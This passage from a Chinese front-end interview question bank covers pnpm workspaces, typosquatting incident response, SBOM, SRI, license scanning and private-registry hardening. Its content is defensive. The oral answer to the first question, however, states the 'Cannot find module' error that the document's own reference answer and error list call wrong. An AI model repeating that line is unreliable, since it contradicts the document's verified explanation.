**面试知识域**：23 包管理与供应链安全
**标签**：workspace、包管理方案
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
某 pnpm Monorepo 结构如下：

~~~
packages/
  app/
    package.json  -> { "name": "@co/app", "dependencies": { "@co/lib": "workspace:*" } }
  lib/
    package.json  -> { "name": "@co/lib", "main": "index.js" }
    index.js      -> module.exports = "lib-v1"
~~~

在 `packages/app` 目录下执行：

~~~js
const lib = require("@co/lib");
console.log(lib);
~~~

请说明：
1. 输出结果是什么？
2. pnpm 在 node_modules 中如何建立 @co/lib 的链接？
3. 如果将 lib 的 package.json 改为 `"main": "src/index.ts"` 且未编译，require 会报什么错？为什么？

**参考答案**：

### 1. 输出结果

```text
lib-v1
```

### 2. pnpm 的链接机制

`workspace:*` 声明后，pnpm 在 `packages/app/node_modules/@co/lib` 创建一个**符号链接，直接指向 workspace 内的源码目录** `packages/lib`（不经过全局 store、不复制文件）：

```text
packages/app/node_modules/
└── @co/
    └── lib -> ../../../lib
```

`require("@co/lib")` 按 Node 解析规则找到 `packages/lib/package.json`，取其 `main` 字段 `index.js`，执行后导出字符串 `"lib-v1"`。正因为是符号链接，改 `lib/index.js` 后 app 侧立即生效，这是 workspace 开发体验的核心。

### 3. main 改为未编译的 src/index.ts 后的报错

抛 `SyntaxError`，而不是 `Cannot find module`。原因：

- Node 的 CJS 加载器解析 `main: "src/index.ts"` 时文件是存在的，所以不会报"找不到模块"。
- Node 对未知扩展名 `.ts` 会按 `.js` 加载器处理，把 TypeScript 源码当 JS 编译；遇到 TS 专有语法（如 `export const lib: string = ...` 的类型标注）直接抛语法错误，实测 Node 20 下为 `SyntaxError: Missing initializer in const declaration`。
- 反过来更危险：如果该 `.ts` 文件恰好不含任何 TS 专有语法，它会被当 JS 正常执行，问题被掩盖到真正写了类型标注才爆发。
- 补充边界：Node ≥ 22.6 可用 `--experimental-strip-types`、Node 23.6+ 默认开启类型剥离，该场景下简单 TS 能直接跑——但这是运行时新特性，库分发绝不能依赖消费者的 Node 版本。

### 正确做法

- 子包用 tsc/tsup/esbuild 构建出产物，`main`/`exports` 指向 `dist`；`files` 只包含产物与类型声明。
- 开发期想直接用 TS 源码，在消费侧用 tsx/ts-node 或 Monorepo 的构建编排（Turborepo 依赖拓扑构建）解决，而不是让 `main` 指向源码。
- 发布时 pnpm 会把 `workspace:*` 自动替换为 lib 的真实版本号（如 `1.0.0`），无需手工维护。


**评分维度**：
- 能正确判断输出结果（25%）
- 能解释 workspace 软链接机制（30%）
- 能分析修改 main 后的报错原因（30%）
- 能给出 Monorepo 子包入口与构建规范（15%）

**常见错误**：

- 认为 `workspace:*` 会把子包复制或打包进 node_modules：实际是符号链接，源码改动即时可见，也因此不存在"装一份旧副本"的问题。
- 认定 require 到 `.ts` 会报 `Cannot find module`：文件存在时 Node 按 JS 解析它，真实报错是 SyntaxError；说错错误类型会暴露没实际踩过坑。
- 发布前忘了把 `main` 从 `src/index.ts` 换成产物路径，消费者一装就崩——发布流水线里应有 `npm pack` + 安装冒烟测试兜底。
- 以为 `workspace:*` 可以原样发布到 registry：发布时它被替换为真实版本号，直接发布带 `workspace:` 协议的包会被 npm 拒绝。


**延伸追问**：
- `workspace:*` 在 `pnpm publish` 时会被替换成什么？
- 如果子包 A 和 B 同时依赖不同版本的 lodash，pnpm 的 node_modules 会怎么组织？

**参考资源**：
- [pnpm - Workspaces](https://pnpm.io/workspaces)
- [Node.js - module resolution](https://nodejs.org/api/modules.html#all-together)
- [npm Docs - package.json main](https://docs.npmjs.com/cli/v10/configuring-npm/package-json#main)

**口头回答版**：
> 输出是 lib-v1。pnpm 会在 app 的 node_modules 里创建一个指向 packages/lib 的软链接，所以 require 会找到 lib/index.js。如果把 main 改成 src/index.ts，Node 不认识 .ts，会报 Cannot find module。正确做法是 main 指向编译后的 .js，或者用 ts-node 做开发时支持。workspace 子包之间用 workspace:* 引用，发布时自动替换成真实版本。

---

<a id="FB-23-SS-A-001"></a>
### FB-23-SS-A-001：谈谈你处理 typosquatting 或恶意包供应链事件的实践经验

**题型**：软技能题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：应急响应、typosquatting
**出现频率**：高频
**预计回答时长**：5-7 分钟

**题目描述**：
假设你所在团队发现 CI 环境中安装了一个 typosquatting 包（如将 `loadash` 误装为 `lodash`），且该包在 postinstall 脚本中尝试读取环境变量。请结合一次真实或假设的应急响应经历，说明你的处理过程与反思。

**参考答案**：

软技能题建议用 STAR 结构讲一个完整事件：情境（Situation）、任务（Task）、行动（Action）、结果（Result），最后落到方法论沉淀。以下是一个可直接套用的回答骨架。

### 情境与任务

在一次例行构建中，CI 安全扫描告警：某项目引入的 `loadash`（注意拼写）与 lodash 仅一字之差，其 `postinstall` 脚本会读取 `process.env` 并发起外网请求。该包是通过一次手滑的 `npm install loadash` 进入依赖树的。我的任务是止血、评估泄露面、修复并防止复发。

### 行动（按时间线）

1. 遏制（当天）：
   - 立即暂停相关 CI pipeline，隔离执行过安装的 runner（重装镜像/销毁容器）。
   - 回滚仓库到引入该包之前的 lockfile，从私有 registry 与代理缓存中拉黑该包，防止其他项目装到。
   - 按"假设妥协"原则处理：凡是这台 runner 和这位同事本地环境中存在过的 secrets（NPM_TOKEN、GITHUB_TOKEN、云密钥），全部轮换，不等确认泄露。
2. 取证（1-2 天）：
   - 固定恶意包 tarball 作为证据，静态分析其 postinstall：读了哪些环境变量、外发到哪个域名。
   - 排查引入路径：`npm why loadash` / 翻 git blame 找到引入的 PR，确认是手误而非账号被盗。
   - 检查该包的下载时间窗内是否有产物流出生产环境；若有，评估产物是否被注入代码。
3. 修复与加固（当周）：
   - 全仓库统一开启 `--ignore-scripts`（CI + 本地 `.npmrc` 模板）。
   - 所有安装流量收敛到企业代理 registry，新增依赖走审批 + typosquatting 拼写检测（编辑距离告警）。
   - 把"依赖新增 PR 必须人工 review"写进分支保护规则。
4. 复盘（次周）：
   - 产出无责复盘报告：时间线、根因（人能手滑 ⇒ 系统必须兜底）、改进项及负责人。

### 结果与反思

- 事件未造成生产数据泄露；秘密轮换在 4 小时内完成。
- 核心反思：供应链安全不能依赖人不犯错，要让错误装不进去（代理准入）、装了不执行（ignore-scripts）、执行了拿不走（最小权限 + egress 限制）。


**评分维度**：
- 能按遏制、取证、修复、加固四步描述应急响应（40%）
- 能体现跨团队协作与决策能力（25%）
- 能提炼出可复用的方法论（25%）
- 表达清晰、案例具体可信（10%）

**常见错误**：

- 叙述止于"删掉恶意包、重装依赖"：没有取证（读过哪些 env、外发与否）和凭据轮换，安全评估不成立。
- 只做技术修复不做流程加固，同样的手滑三个月后换一个包名再次发生。
- 复盘会变成追责当事人，而不是修系统（准入、脚本白名单、代理 registry），团队以后倾向于隐瞒不报。
- 讲述全是"我用了什么工具"，没有跨团队协同（安全、运维、业务方沟通）和时间紧迫感，软技能题答成了工具说明书。


**延伸追问**：
- 如果恶意包已经随产物发布到 CDN，如何评估用户侧影响？
- 你们团队如何防止再次出现 typosquatting 包？

**参考资源**：
- [npm Docs - Responding to vulnerabilities](https://docs.npmjs.com/reporting-malware-in-an-npm-package)
- [Socket.dev - Supply Chain Security](https://socket.dev/)
- [Snyk - Typosquatting](https://snyk.io/blog/typosquatting-attacks/)

**口头回答版**：
> 我会先停掉受影响的 CI，回滚到干净的 lockfile，隔离 runner。然后取证：看恶意包是从哪引入的，postinstall 做了什么，有没有读到敏感 token。接着清理所有仓库和本地 node_modules，轮换 token。事后加固：CI 默认 ignore-scripts，用私有 registry 做扫描，新增依赖要审批，引入 typosquatting 检测。最后写复盘，更新应急手册。关键是先假设最坏情况已经泄露，不能存侥幸。

---

<a id="FB-23-CO-A-016"></a>
### FB-23-CO-A-016：lockfile 中的 integrity 校验与 SBOM 清单有什么核心区别？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：校验、SBOM
**出现频率**：低频
**预计回答时长**：5-7 分钟

**题目描述**：
在供应链安全语境下，`package-lock.json` / `pnpm-lock.yaml` 中的 `integrity` 字段与 SBOM（Software Bill of Materials）都用于描述依赖。请说明：
1. 两者的核心目标分别是什么？
2. 它们在信息粒度、生成时机、使用场景上有何差异？
3. 企业合规流程中应如何配合使用这两者？

**参考答案**：

一句话区分：integrity 回答"这个文件是不是当初锁定的那个文件"（防伪），SBOM 回答"这个软件由哪些组件构成、各自什么许可证和来源"（可追溯与合规）。

### 核心目标对比

| 维度 | lockfile 的 integrity | SBOM |
|------|----------------------|------|
| 目标 | 防止依赖内容被篡改 | 组件清单化，支撑合规与漏洞定位 |
| 技术基础 | 密码学哈希（SRI，sha512-...） | 标准格式（SPDX / CycloneDX / SWID） |
| 校验方式 | 安装时自动比对，不符即报错中断 | 生成后被审计/扫描系统消费，不参与安装 |

### 粒度、时机与场景

- 信息粒度：integrity 精确到每个 tarball 文件；SBOM 精确到组件级，除名称版本外还包含许可证、供应商、下载来源、哈希、依赖关系树。
- 生成时机：integrity 在首次安装解析时由包管理器写入 lockfile，每次安装自动校验；SBOM 通常在构建/发布阶段由 cdxgen、syft、`npm sbom` 等工具基于 lockfile 或依赖树生成。
- 使用场景：integrity 服务于"构建可复现 + 防中间人/缓存污染"；SBOM 服务于漏洞响应（某组件爆 CVE 时秒级定位受影响产品）、许可证合规审计、客户/监管交付（如美国 EO 14028 对供应商的 SBOM 要求）。

### 企业合规流程中的配合

1. 开发阶段：lockfile 提交 Git，CI 用 `--frozen-lockfile` + integrity 校验保证每次构建的输入一致且未篡改。
2. 发布阶段：以 lockfile 为输入生成 SBOM，随产物归档（产物版本 ↔ SBOM 一一对应）。
3. 运营阶段：SBOM 持续喂给漏洞库（OSV/NVD）做增量监控；新 CVE 披露时靠 SBOM 反查影响面，靠 lockfile 精确定位修复版本。
4. 审计阶段：lockfile + integrity 证明"装的没被换"，SBOM 证明"用的都合规"，两者同时出示才构成完整证据链。


**评分维度**：
- 能准确区分 integrity 与 SBOM 的核心目标（30%）
- 能从粒度、生成时机、使用场景三方面对比（35%）
- 能说明企业合规流程中如何配合使用（25%）
- 能提到 SPDX/CycloneDX 等 SBOM 标准（10%）

**常见错误**：

- 认为"lockfile 的 integrity 校验全绿 = 软件合规"：integrity 不含许可证信息，GPL 依赖混进来它一个字都不会说。
- 把 SBOM 当成"导出一份依赖名单"：缺许可证、供应商、哈希、依赖关系字段的清单不满足 SPDX/CycloneDX 的合规要求。
- 只在客户索要时手工补一份 SBOM，不随每次发版更新——清单与实际产物脱节后等于没有。
- 指望 SBOM 里的哈希替代安装时校验：SBOM 是事后凭证，不参与安装过程的任何机器校验，防篡改只能靠 lockfile integrity。


**延伸追问**：
- 如何从现有的 lockfile 自动生成符合 SPDX 或 CycloneDX 标准的 SBOM？
- 如果 lockfile 中的 integrity 校验通过，是否还需要单独对 SBOM 做签名？

**参考资源**：
- [W3C - Subresource Integrity](https://www.w3.org/TR/SRI/)
- [CycloneDX](https://cyclonedx.org/)
- [SPDX](https://spdx.dev/)

**口头回答版**：
> integrity 是验证文件有没有被篡改的哈希校验，SBOM 是描述软件由哪些组件组成的清单。integrity 粒度到 tarball，主要在安装构建时用；SBOM 粒度到组件，包含许可证、来源，通常在发布交付时用。企业应该把 lockfile 提交 Git，CI 校验 integrity，发版时自动生成 SBOM，漏洞爆发时靠 SBOM 快速定位影响范围。

---

<a id="FB-23-SC-A-001"></a>
### FB-23-SC-A-001：前端 CDN 资源如何引入 Subresource Integrity（SRI）并与 CI 构建流程集成？

**题型**：场景设计题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：供应链安全、subresource-integrity
**出现频率**：低频
**预计回答时长**：5-7 分钟

**题目描述**：
团队使用 CDN 加载 React、lodash 等第三方库，希望防止 CDN 被劫持导致加载恶意脚本。请说明：
1. SRI 的基本原理与 `<script integrity="...">` 的使用方式；
2. 如何在 CI 中自动为 CDN 资源生成 integrity 属性？
3. 当 CDN 资源升级版本时，如何保证 SRI 值同步更新？

**参考答案**：

核心思路：SRI 让浏览器按内容哈希校验 CDN 资源，CI 负责"生成哈希、注入模板、版本升级时同步刷新"，三者缺一环都会失效。

### SRI 原理与用法

```html
<script src="https://cdn.example.com/react@18.2.0/umd/react.production.min.js"
        integrity="sha384-oBqDVmMz4fnFO9gybB8f7Kc6kR5z2J3x0y0P1y2z3A4b5C6d7E8f9G0h1I2j3K4l"
        crossorigin="anonymous"></script>
```

浏览器下载完资源后计算其哈希，与 `integrity` 比对，不一致则拒绝执行并上报告警。注意：

- `crossorigin="anonymous"` 必须写，且 CDN 必须返回 `Access-Control-Allow-Origin`——跨域资源没有 CORS 许可时浏览器拿不到内容做校验，会直接拒绝加载。
- `link[rel=stylesheet]`、`link[rel=modulepreload]` 同样支持 integrity，别只盖 script。

### CI 自动生成 integrity

1. 命令行（可在 CI 脚本中直接跑）：

```bash
openssl dgst -sha384 -binary react.production.min.js | openssl base64 -A
```

2. 构建插件（推荐，免维护）：
   - webpack：`webpack-subresource-integrity`，对构建产物自动计算并注入 HTML。
   - Vite：`vite-plugin-sri`。
3. 对"引用第三方 CDN"的场景：CI 中先把目标版本下载下来，本地计算哈希后注入 HTML 模板，同时把文件归档到自有对象存储作为 fallback 源。

### 版本升级时的同步策略

- CDN URL 必须钉死完整版本号（`react@18.2.0`），严禁 `latest` 或 `^18` 这类会漂移的写法——内容一变哈希即失效，页面直接白屏。
- 把 CDN URL 与 integrity 放在同一份配置/manifest 中，Renovate 升级依赖时同步刷新；CI 加一步校验：重新下载 URL 计算哈希，与仓库中的 integrity 不一致则构建失败。
- 配置 fallback：`onerror` 加载本地备份或备用 CDN，避免 SRI 校验失败造成硬宕机。

### 边界认知

- SRI 保证"内容没被换"，不保证"来源可信"：如果第一次取哈希时拿到的就是投毒版本，SRI 会忠实地帮你锁住恶意文件。来源可信要靠 pin 版本 + 私有镜像 + 内容审查解决。
- SRI 与 CSP 互补：CSP 限制"从哪里加载"，SRI 校验"加载的内容没变"。


**评分维度**：
- 能解释 SRI 原理与 HTML 用法（25%）
- 能给出 CI 中生成 integrity 的具体命令或脚本（30%）
- 能说明版本升级时如何保证 SRI 同步（30%）
- 能提到 CORS、CSP、fallback 等注意事项（15%）

**常见错误**：

- 加了 integrity 却漏写 `crossorigin="anonymous"`，或 CDN 没开 CORS：浏览器直接拒载，线上白屏。
- CDN 链接写 `latest`/大版本范围，上游一更新 SRI 全部失效。
- 只给 script 加 integrity，漏掉 stylesheet 和 modulepreload，攻击面留了一半。
- 以为 SRI 能防"CDN 本身就投了毒"：SRI 锁的是第一次见到的内容，首次生成哈希的来源审查才是关键。


**延伸追问**：
- 如果 CDN 被劫持且同时返回了正确的 integrity 对应的恶意文件，SRI 还能防御吗？
- 如何在 SSR 框架（如 Next.js）中为动态注入的 CDN 脚本加 SRI？

**参考资源**：
- [MDN - Subresource Integrity](https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity)
- [webpack-subresource-integrity](https://github.com/waysact/webpack-subresource-integrity)
- [W3C - SRI](https://www.w3.org/TR/SRI/)

**口头回答版**：
> SRI 是给外部 CDN 资源加一个 integrity 哈希，浏览器下载后校验，不一致就不执行。CI 里可以用 openssl 或 Node 脚本算 sha384-base64。最好用 webpack-subresource-integrity 或 vite-plugin-sri 自动生成。CDN URL 要写死版本号，不能写 latest，升级时 integrity 要一起更新，CI 要重新校验。CDN 还要支持 CORS，不然跨域校验会失败。

---

<a id="FB-23-PE-A-015"></a>
### FB-23-PE-A-015：前端项目依赖数量庞大时，如何优化许可证扫描的性能与准确性？

**题型**：性能优化题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：许可证合规、devDependencies
**出现频率**：低频
**预计回答时长**：5-7 分钟

**题目描述**：
一个大型前端 Monorepo 有 2000+ 个依赖包，使用 `license-checker` 扫描一次需要数分钟，且经常出现 false positive（如 devDependencies 被误判）和 false negative（如嵌套依赖许可证缺失）。请说明优化方案。

**参考答案**：

优化分两条线：性能上"少扫、增量扫、并行扫"，准确性上"标准化 SPDX、兜底 LICENSE 文件、正确处理双许可证"。

### 性能优化

1. 换数据源：不遍历 node_modules 读几千个 package.json，改为直接解析 lockfile。pnpm 项目用 `pnpm licenses list`（基于 lockfile，秒级）；其他可用 cdxgen/syft 以 lockfile 为输入生成清单。
2. 增量扫描：以 lockfile diff 为触发，只处理新增/变更的包；已扫描的"包@版本 → 许可证结论"落库或缓存为 JSON，下次直接命中。
3. 范围裁剪：产物合规只需扫进入产物的依赖（dependencies），devDependencies 单独一套宽松策略（注意：被源码 import 进产物的 dev 依赖仍要纳入）。
4. 并行与 I/O：必须读 node_modules 时，用 worker 并行读 package.json，避免同步串行 I/O；Monorepo 按子包拆分任务并行执行。

### 准确性优化

1. 字段优先级：`license`（SPDX 表达式）→ `licenses` 数组（老格式）→ 包根目录 LICENSE/COPYING 全文识别（用 go-license-detector 类工具判定最相近的 SPDX ID）→ 标记 UNKNOWN 进人工队列。
2. 双许可证：`(MIT OR Apache-2.0)` 是可二选一，按企业策略取允许分支并记录选择；不要把 OR 表达式当未知许可证误杀。
3. 误判治理：内部私有包标 `"UNLICENSED"` 应走白名单豁免而不是拦截；`SEE LICENSE IN LICENSE.txt` 类非标准写法要建立映射表。
4. 版本维度合并：同一包多个版本许可证相同时合并报告，降低噪音。

### 流程集成

- PR 阶段只对变更依赖做许可证检查（快、反馈及时）；发版前做全量扫描并导出 SPDX/CycloneDX 随产物归档。
- 禁止清单（如 GPL-3.0、AGPL-3.0、UNKNOWN）CI 直接阻断；条件清单（LGPL/MPL）走人工审批工单。


**评分维度**：
- 能给出减少范围、增量扫描、并行化等性能优化手段（35%）
- 能提出标准化 SPDX、处理 dual license、补充缺失信息等准确性方案（35%）
- 能说明 CI 门禁、例外审批、SBOM 输出等流程集成（20%）
- 能结合 Monorepo 场景说明（10%）

**常见错误**：

- 每次 CI 全量遍历 2000+ 个 node_modules 目录，不做增量也不缓存结论，扫描从分钟级拖到流水线不可用。
- 只认 `license` 字段，遇到 `licenses` 数组或 `SEE LICENSE IN ...` 就误判 UNKNOWN，人工队列被误报淹没。
- 用字符串相等比较许可证：`(MIT OR Apache-2.0)`、`MIT OR Apache-2.0`（少括号）、`Apache 2.0`（非标准写法）全部漏判或误判，必须上 SPDX 表达式解析器。
- 为提速把 devDependencies 整体排除：被打包进产物的 dev 依赖（误放进 devDependencies 的运行时库）同样有 copyleft 风险。


**延伸追问**：
- `pnpm licenses list` 与 `license-checker` 在实现原理上有何差异？
- 如何处理某个依赖的 package.json 没有 license 字段但根目录有 LICENSE 文件的情况？

**参考资源**：
- [license-checker](https://github.com/davglass/license-checker)
- [pnpm - licenses list](https://pnpm.io/cli/licenses)
- [SPDX License List](https://spdx.org/licenses/)

**口头回答版**：
> 大型项目做许可证扫描要优化性能和准确性。性能上可以减少范围、只扫新增依赖、并行化、用 pnpm licenses list 直接解析 lockfile。准确性上要标准化 SPDX 表达式、处理 dual license、补充缺失的 license 字段、合并重复项。CI 里增量检查 PR，发版前全量扫描，结果导出 SBOM。还要建立禁止许可证清单和例外审批流程。

---

<a id="FB-23-EN-A-017"></a>
### FB-23-EN-A-017：在 pnpm Monorepo 中如何落地供应链纵深防御体系？

**题型**：工程化题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：pnpm、纵深防御
**出现频率**：低频
**预计回答时长**：5-7 分钟

**题目描述**：
供应链攻击可能发生在依赖引入、安装、构建、发布的任何阶段。针对一个使用 pnpm 的 Monorepo，请设计一套纵深防御体系，覆盖从 registry 到 CI 再到开发者本地的多个层面。

**参考答案**：

纵深防御的原则是任何单层失守都不致命：依赖从引入到上线的每个环节都有独立的检查点，且尽量用 pnpm 的原生能力把规则固化下来。

### 分层设计

```text
来源层：私有代理 registry + 签名/provenance 校验
  ↓
引入层：依赖审批 + typosquatting 检测 + 许可证预检
  ↓
安装层：ignore-scripts + frozen-lockfile + integrity 校验
  ↓
构建层：SBOM 生成 + 幽灵依赖检测 + 沙箱构建
  ↓
发布层：provenance/签名 + 产物哈希比对
  ↓
运营层：漏洞监控 + SLA + 应急演练
```

### 各层在 pnpm Monorepo 中的落地

1. 来源层：workspace 根 `.npmrc` 统一指向企业代理 registry，子包禁止覆盖；代理层校验上游 provenance 与 integrity。
2. 引入层：新增依赖 PR 触发自动评论（体积、许可证、维护活跃度、风险评分，可接 Socket/Snyk API）；高风险包（带安装脚本、新发布、低下载量）走人工审批。
3. 安装层：
   - 根 `.npmrc`：`ignore-scripts=true`，配合 package.json 中 `pnpm.onlyBuiltDependencies` 白名单放行 esbuild/sharp 等确需构建的包（pnpm 默认就不执行非白名单包的安装脚本）。
   - CI：`pnpm install --frozen-lockfile`，lockfile 或 integrity 不一致直接失败。
4. 构建层：`pnpm licenses list` + cdxgen 生成 SBOM；`import/no-extraneous-dependencies` 卡死幽灵依赖；构建跑在限制出网的容器里。
5. 发布层：内部包 `pnpm publish --provenance`（或企业内网 Sigstore）；产物哈希与 SBOM 记录比对后才允许进制品库。
6. 运营层：OSV/npm advisory 订阅 + 定期重扫历史 SBOM；漏洞 SLA（critical 24h / high 7d 量级）+ 每季度红蓝演练。

### pnpm 特性带来的天然优势

- 严格依赖树：不声明就 resolve 不到，攻击面天然小；前提是不开 `shamefully-hoist`。
- `pnpm.overrides`：漏洞包可在根目录一键强压到安全版本，应急修复分钟级。
- `pnpm audit` + `pnpm licenses list`：直接读 lockfile，不依赖安装，适合任何节点快速检查。

### 度量指标

依赖审批覆盖率、ignore-scripts 执行率、白名单包数量变化、漏洞 MTTR、SBOM 生成率、provenance 发布占比。没有指标的防御体系无法证明自己在变好。


**评分维度**：
- 能画出纵深防御分层架构（25%）
- 能在来源、引入、安装、构建、发布、运营各层给出具体措施（45%）
- 能结合 pnpm 特性说明（20%）
- 能提出可量化的安全指标（10%）

**常见错误**：

- 所有防御都堆在 CI 的一次 `pnpm audit` 上，开发者本地、发布层、运行时完全裸奔，单层失守即全线失守。
- 为兼容老工具在根目录开 `shamefully-hoist=true` 且不收敛，严格依赖树名存实亡，幽灵依赖和蹭包照旧。
- 不开 `onlyBuiltDependencies` 白名单而是整体放开脚本执行（或反过来一刀切导致 esbuild 装不上后又整体关闭 ignore-scripts）。
- 措施上线一堆却没有 MTTR、拦截数等指标，年底评审说不出体系有没有效。


**延伸追问**：
- 如果业务方抱怨 `ignore-scripts` 导致某些原生模块无法安装，你如何平衡安全与效率？
- 私有代理 registry 如何与 Sigstore provenance 集成？

**参考资源**：
- [pnpm - Security](https://pnpm.io/security)
- [Socket.dev](https://socket.dev/)
- [OpenSSF SLSA](https://slsa.dev/)

**口头回答版**：
> 供应链纵深防御要分来源、引入、安装、构建、发布、运营六层。来源层用私有代理 registry 加签名验证；引入层新增依赖要审批，做 typosquatting 检测；安装层默认 ignore-scripts，CI 冻结 lockfile 并校验 integrity；构建层生成 SBOM，沙箱构建；发布层要 provenance 和签名；运营层监控漏洞、定 SLA、定期演练。pnpm 的严格依赖树、audit、licenses list 都是很好的能力。

---

<a id="FB-23-SE-A-014"></a>
### FB-23-SE-A-014：企业私有 npm registry（Verdaccio / Nexus）有哪些常见安全风险与加固措施？

**题型**：安全题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：私有仓库、插件
**出现频率**：中频
**预计回答时长**：5-7 分钟

**题目描述**：
企业通常使用 Verdaccio、Nexus 或 Artifactory 搭建私有 npm registry。请说明：
1. 私有 registry 可能面临哪些具体安全风险（身份认证、权限控制、上游污染、配置错误等）？
2. 针对这些风险应如何加固？
3. 如何监控和审计私有 registry 的使用情况？

**参考答案**：

私有 registry 改变了攻击面但没有消灭它：攻击从"公网投毒"变成"账号盗用、上游污染、权限误配"，加固要围绕认证授权、上游信任、配置与审计四条线展开。

### 常见安全风险

1. 认证与发布权限：
   - 未关匿名访问/匿名 publish，内网任何人都能推包。
   - publish token 长期有效、全组共享、离职不回收。
2. 权限边界：
   - 内部包与普通包无 scope 隔离，A 团队的 token 能覆盖 B 团队的包。
   - `unpublish` 权限过宽，被滥用后可删除正在使用的版本。
3. 上游污染：
   - uplink 指向不可信镜像且不校验 integrity，脏 tarball 进入缓存后长期服务全公司。
   - 上游删除了某个版本，缓存中的旧版本继续被新安装引用，形成"幽灵版本"。
4. 配置与信息泄露：
   - `config.yaml`/`.env` 明文写 JWT secret、数据库口令并进 Git。
   - 管理接口（如 Verdaccio 的 `/-/all`、Web UI）对公网开放。
5. 审计缺失：无 publish/download 日志或日志不入系统，出事后无法回答"谁、什么时间、推了什么"。

### 加固措施

- 认证授权：关闭匿名 publish；接 SSO/LDAP；按 scope 做团队级读写分离（`@company/*` 只有 CI 流水线账号可 publish，开发者只读）；token 短期化并定期轮换；`unpublish` 收敛到管理员。
- 上游信任：uplink 只配官方 registry 与可信内部源；缓存入库前校验 tarball integrity 与上游元数据一致；对关键依赖要求 provenance/签名。
- 网络与配置：registry 只在内网/VPN 可达；强制 TLS；管理接口 IP 白名单 + 独立鉴权；secret 放 Vault/KMS，配置文件零明文。
- 防 dependency confusion：`@company/*` scope 配置为只解析内部源、绝不回源公共 registry；同时在公共 registry 注册同名占位包作为纵深防御。

### 监控与审计

- publish/unpublish/download 全量进日志中心，对接 SIEM。
- 主动告警：非工作时间发布、单包短时间被大量项目首次下载、scope 权限变更、unpublish 操作。
- 对发布包做异步扫描（CVE、安装脚本、可疑网络/文件 API），命中即隔离。
- 定期备份元数据与 tarball，并演练"registry 整体重建"的恢复流程。


**评分维度**：
- 能列举私有 registry 的 3 种以上安全风险（30%）
- 能给出认证、授权、上游、网络、配置等加固措施（40%）
- 能说明监控审计方案（20%）
- 能结合具体工具（Verdaccio/Nexus）说明（10%）

**常见错误**：

- 认为"内网部署 = 天然安全"，不做认证和 scope 权限划分——内部账号被盗或离职员工都是真实威胁。
- uplink 图快配了来路不明的镜像且不校验 integrity，上游被污染一次，缓存把脏包服务给全公司几个月。
- publish token 贴在 CI 脚本里或全组共享，人员离职也不轮换，事后无法定位发布者。
- 只被动存日志不做主动告警，包被 unpublish 或篡改数周后由用户报障才发现。


**延伸追问**：
- 如果私有 registry 的某包被误发布为恶意版本，如何在不影响业务的前提下快速回滚？
- Verdaccio 的 uplink 配置中，如何避免缓存上游被删除的版本？

**参考资源**：
- [Verdaccio Docs - Security](https://verdaccio.org/docs/security)
- [Nexus Repository Manager - Security](https://help.sonatype.com/repomanager3/nexus-repository-administration/security)
- [npm Docs - Creating and viewing access tokens](https://docs.npmjs.com/creating-and-viewing-access-tokens)

**口头回答版**：
> 私有 registry 风险包括弱认证、匿名发布、权限配置错误、上游污染、配置泄露、日志缺失。加固要关匿名 publish、按 scope 分权限、token 定期轮换、上游做 integrity 校验、用 TLS、secret 不放配置文件。监控要记录 publish/download 事件，对接 SIEM，扫描恶意包。私有包用 @company scope，CI 发布，不要本地 publish。

---

<a id="FB-23-SD-A-001"></a>
### FB-23-SD-A-001：在组件库/插件平台中，如何设计 peerDependencies 机制以避免多版本 React/Vue 冲突？

**题型**：系统设计题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：架构设计、peerDependencies
**出现频率**：低频
**预计回答时长**：5-7 分钟

**题目描述**：
公司维护一套基于 React 的组件库和大量业务插件，经常出现业务方反馈“两个 React 实例导致 Hook 报错”或“Context 传不下去”。请设计一套 peerDependencies 机制，要求：
1. 组件库如何声明 peerDependencies？
2. 插件如何与宿主项目共享 React 版本？
3. 当业务方必须使用不同 React 版本时，如何优雅降级或隔离？

**参考答案**：

设计原则：React 在同页运行时里必须是"单例"，组件库和插件只声明"我需要宿主给我 React"，绝不自己带一份。

### 1. 组件库的 peerDependencies 声明

```json
{
  "peerDependencies": {
    "react": ">=16.8.0 <19.0.0",
    "react-dom": ">=16.8.0 <19.0.0"
  },
  "peerDependenciesMeta": {
    "react-dom": { "optional": true }
  },
  "devDependencies": {
    "react": "^18.2.0",
    "react-dom": "^18.2.0"
  }
}
```

- peer 范围用区间而非精确版本：写成 `"react": "18.2.0"` 会让宿主升到 18.3 就冲突告警。
- 可选 peer（如只有部分组件用到 react-dom）用 `peerDependenciesMeta.optional` 标记，避免宿主缺装时安装失败。
- devDependencies 里放一份 React 供本地开发/测试，发布时不会传递。

### 2. 插件与宿主共享版本

- 所有插件同样只声明 peerDependencies；宿主项目安装唯一一份 React，组件库与全部插件共享同一实例——Context、Hooks 都建立在"同一份 React 模块对象"上，多实例直接报 `Invalid hook call` 或 Context 失效。
- Monorepo 场景用 pnpm catalogs 统一 React 版本声明，避免各子包写出不同范围。
- 验收手段：CI 跑 `npm ls react` / `pnpm why react`，出现多版本即失败；用 `@manypkg/cli` 检查各包 peer 范围一致性。

### 3. 业务方必须用不同 React 版本时的隔离方案

1. 微前端隔离（推荐）：不同 major 的 React 放在不同子应用，通过 qiankun/Module Federation/iframe 隔离运行时，各自带各自 React；跨子应用通信走自定义事件而非共享 Context。
2. 多产物分发：组件库发布 `dist/react17` 与 `dist/react18` 条件入口，宿主按自身版本选用；适合 API 差异可适配的场景。
3. webpack/vite alias：仅适用于"独立渲染树"（如嵌入的独立小部件），把该子树的 react 指向另一版本。同一渲染树内混用两个 React 必然崩，alias 不能这么用。

### 4. 流程保障

- 组件库 CI 建 peer 版本矩阵（React 16/17/18 各跑一遍测试），防止"只在最新版测过"。
- 支持矩阵写进文档与 README；React 升 major 时组件库先发 beta，业务方灰度验证后再转正。


**评分维度**：
- 能正确说明组件库 peerDependencies 声明方式（25%）
